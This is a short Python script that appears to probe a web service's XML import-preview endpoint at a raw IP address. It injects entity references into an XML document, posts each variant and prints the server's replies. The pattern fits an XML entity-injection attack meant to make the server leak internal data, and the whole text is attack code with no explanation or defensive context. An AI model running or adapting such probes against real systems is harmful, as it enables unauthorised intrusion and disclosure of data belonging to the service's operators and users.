import urllib.request, urllib.error, time, re

B = 'http://89.108.127.99:8097'
doc = open('/tmp/mr/doc.xml', encoding='utf-8').read()
for name, ent in [('ledger', '&ledgerProfile;'), ('catalog', '&integrationCatalog;'), ('footer', '&footer;')]:
    xml = doc.replace('<m:Narrative>&footer;</m:Narrative>', '<m:Narrative>' + ent + '</m:Narrative>')
    r = urllib.request.Request(B + '/api/imports/preview', data=xml.encode(),
                               headers={'Content-Type': 'application/xml'}, method='POST')
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            body = resp.read().decode('utf-8', 'replace')
            print(f'== {name} {resp.status} ==')
            print(body[:2500])
    except urllib.error.HTTPError as e:
        print(f'== {name} {e.code} ==')
        print(e.read().decode('utf-8', 'replace')[:800])
    time.sleep(0.3)
print('DONE')
